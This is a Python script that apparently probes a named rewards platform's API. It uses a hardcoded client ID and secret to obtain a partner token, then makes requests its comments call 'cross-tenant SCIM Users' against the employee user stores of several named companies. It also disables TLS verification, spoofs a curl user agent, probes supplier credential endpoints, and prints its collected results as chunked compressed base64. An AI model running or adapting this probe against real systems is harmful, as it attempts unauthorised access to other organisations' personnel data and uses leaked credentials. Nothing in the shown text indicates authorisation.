import json, base64, zlib, http.client, ssl
import urllib.parse as UP

HOST = 'api.rewardgateway.net'
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE
OUT = {}

CID = 'e4d291779a69fc2844db37dd30f463ec'
CSEC = '200682950fbf2391c02301865b921d35'

SCIM_ACC = 'application/scim+json'
V3_ACC = 'application/vnd.rewardgateway+json;version=3.0'
JSON_ACC = 'application/json'


def req(method, path, headers=None, body=None, timeout=25):
    try:
        c = http.client.HTTPSConnection(HOST, 443, timeout=timeout, context=CTX)
        h = {'User-Agent': 'curl/8.5.0'}
        if headers:
            h.update(headers)
        c.request(method, path, body=body, headers=h)
        r = c.getresponse()
        b = r.read(300000)
        hd = {}
        for k, v in r.getheaders():
            lk = k.lower()
            if lk in ('server', 'content-type', 'content-length', 'location', 'www-authenticate'):
                hd[lk] = v
        c.close()
        return r.status, hd, b
    except Exception as e:
        return -1, {}, repr(e).encode()[:200]


def rec(s, hd, b, blen=110):
    r = {'s': s}
    if hd.get('location'):
        r['loc'] = hd['location'][:300]
    if hd.get('server'):
        r['srv'] = hd['server'][:40]
    if hd.get('content-type'):
        r['ct'] = hd['content-type'][:50]
    r['n'] = len(b)
    if b:
        r['b'] = b[:blen].decode('utf8', 'replace').replace('\r', ' ').replace('\n', ' ')
    return r


def follow(u):
    """follow a Location value when it points at HOST; return (host, path)"""
    if u.startswith('https://'):
        rest = u[len('https://'):]
        host, _, p = rest.partition('/')
        return host, '/' + p
    if u.startswith('http://'):
        rest = u[len('http://'):]
        host, _, p = rest.partition('/')
        return host, '/' + p
    return HOST, u


# --- egress IP ---
try:
    c = http.client.HTTPSConnection('api.ipify.org', 443, timeout=12, context=CTX)
    c.request('GET', '/', headers={'User-Agent': 'curl/8.5.0'})
    r = c.getresponse()
    OUT['egress'] = r.read(100).decode('utf8', 'replace').strip()
    c.close()
except Exception as e:
    OUT['egress'] = repr(e)[:100]

# --- 1. partner 179 token from container egress ---
body = UP.urlencode({'grant_type': 'partner', 'client_id': CID, 'client_secret': CSEC,
                     'partner_id': '179'}).encode()
st, hd, b = req('POST', '/auth/access_token',
                {'Content-Type': 'application/x-www-form-urlencoded', 'Accept': V3_ACC}, body)
TOK = ''
try:
    j = json.loads(b)
    TOK = j.get('access_token', '')
    OUT['auth'] = {'s': st, 'toklen': len(TOK), 'exp': j.get('expires_in')}
except Exception:
    OUT['auth'] = {'s': st, 'b': b[:200].decode('utf8', 'replace')}

AH = {'Authorization': 'Bearer ' + TOK}

# --- 2. cross-tenant SCIM Users (proper SCIM Accept) ---
UUIDs = [
    ('comcast18642', '8bc011d8-ee32-4270-a26f-b7fb417968f1'),
    ('bam7532', '8bc011d2-0a4b-47a9-8c42-e5f7c91c720f'),
    ('causeway459', '8bc011dd-3b95-45c4-b29b-8931955d8577'),
    ('umusic496', '8bc011ce-20db-4680-a9a9-89ce6f7e8073'),
    ('itv1822', '8bc011d9-1588-4b4d-939c-47c7ea3e32b1'),
    ('tesco25206', '8bc011da-a152-4101-b743-9303e5430fb7'),
    ('fourfront32827', '8bc011a0-05a3-4641-a4e4-222f957eb4b6'),
    ('inpex40160', '9109dda1-469f-4b84-8b1d-2635bdbf5aa8'),
    ('esp41406', '91c19309-60f5-46d8-8239-6ec51864426a'),
    ('ldk44837', '935ebae7-0447-44fa-aa58-eec1745bd62e'),
]

for name, u in UUIDs:
    p = '/%s/scim/v2/Users?startIndex=1&count=1' % u
    s, hd, b = req('GET', p, dict(AH, Accept=SCIM_ACC))
    r = rec(s, hd, b, 150)
    # pull totalResults if json
    try:
        jj = json.loads(b)
        if 'totalResults' in jj:
            r['tot'] = jj.get('totalResults')
            r['b'] = r['b'][:60]
    except Exception:
        pass
    OUT['u_' + name] = r
    if s in (301, 302) and hd.get('location'):
        host, path = follow(hd['location'])
        OUT['u_' + name]['fl'] = host
        if host == HOST:
            s2, hd2, b2 = req('GET', path, dict(AH, Accept=SCIM_ACC))
            OUT['u_' + name + '_f'] = rec(s2, hd2, b2, 150)

# --- 3. SCIM metadata endpoints (bare + prefixed) ---
meta_bare = ['/scim/v2/ServiceProviderConfig', '/scim/v2/ServiceProviderConfigs',
             '/scim/v2/Schemas', '/scim/v2/ResourceTypes', '/scim/v2/Groups']
for p in meta_bare:
    s, hd, b = req('GET', p, dict(AH, Accept=SCIM_ACC))
    OUT['m' + p.replace('/scim/v2/', '')] = rec(s, hd, b, 180)

CU = '8bc011d8-ee32-4270-a26f-b7fb417968f1'
BU = '8bc011d2-0a4b-47a9-8c42-e5f7c91c720f'
for nm, pref in (('c', CU), ('b', BU)):
    for e in ('ServiceProviderConfig', 'Schemas', 'ResourceTypes', 'Groups'):
        p = '/%s/scim/v2/%s' % (pref, e)
        s, hd, b = req('GET', p, dict(AH, Accept=SCIM_ACC))
        OUT['m%s_%s' % (nm, e)] = rec(s, hd, b, 180)

# no-token baselines for metadata
for e in ('ServiceProviderConfig', 'Groups'):
    s, hd, b = req('GET', '/scim/v2/' + e, {'Accept': SCIM_ACC})
    OUT['nt_' + e] = rec(s, hd, b, 100)

# --- 4. explain the 302: sample SCIM call with versioned Accept ---
p = '/%s/scim/v2/Users?startIndex=1&count=1' % CU
s, hd, b = req('GET', p, dict(AH, Accept=V3_ACC))
OUT['v302'] = rec(s, hd, b, 120)
if s in (301, 302) and hd.get('location'):
    host, path = follow(hd['location'])
    OUT['v302']['fl'] = host
    if host == HOST:
        s2, hd2, b2 = req('GET', path, dict(AH, Accept=SCIM_ACC))
        OUT['v302_f'] = rec(s2, hd2, b2, 120)

# --- 5. IP-whitelist / awselb 403 evidence (Bearer + v3 Accept) ---
wl = [
    '/v3/retailmeta/suppliers',
    '/v3/retailmeta/suppliers/1',
    '/v3/retailmeta/suppliers/1/credentials',
    '/helpers/lookup-scopes?scopes=scim.readOnly',
    '/helpers/lookup-scopes?scopes=user.read',
    '/helpers/lookup-scopes',
    '/me',
]
for p in wl:
    s, hd, b = req('GET', p, dict(AH, Accept=JSON_ACC))
    OUT['w_' + p.split('?')[0].strip('/').replace('/', '_') + ('_' + p.split('=')[-1] if '?' in p else '')] = rec(s, hd, b, 130)

# no-token 403 baseline
s, hd, b = req('GET', '/v3/retailmeta/suppliers/1/credentials', {'Accept': JSON_ACC})
OUT['nt_rmcred'] = rec(s, hd, b, 130)

# full raw capture of one awselb 403 (all headers + body)
s, hd, b = req('GET', '/v3/retailmeta/suppliers/1/credentials', dict(AH, Accept=JSON_ACC))
try:
    c = http.client.HTTPSConnection(HOST, 443, timeout=25, context=CTX)
    c.request('GET', '/v3/retailmeta/suppliers/1/credentials', headers=dict(AH, Accept=JSON_ACC, **{'User-Agent': 'curl/8.5.0'}))
    r = c.getresponse()
    hdrs = r.getheaders()
    bb = r.read(2000)
    c.close()
    OUT['raw403'] = {'hdrs': [k + ': ' + v for k, v in hdrs][:20],
                     'body': bb[:400].decode('utf8', 'replace')}
except Exception as e:
    OUT['raw403'] = {'err': repr(e)[:120]}

raw = json.dumps(OUT, default=str).encode()
b64 = base64.b64encode(zlib.compress(raw, 9)).decode()
print('B64LEN %d RAW %d' % (len(b64), len(raw)), flush=True)
CH = 1000
for i in range(0, len(b64), CH):
    print('CHUNK%d|%s' % (i // CH, b64[i:i + CH]), flush=True)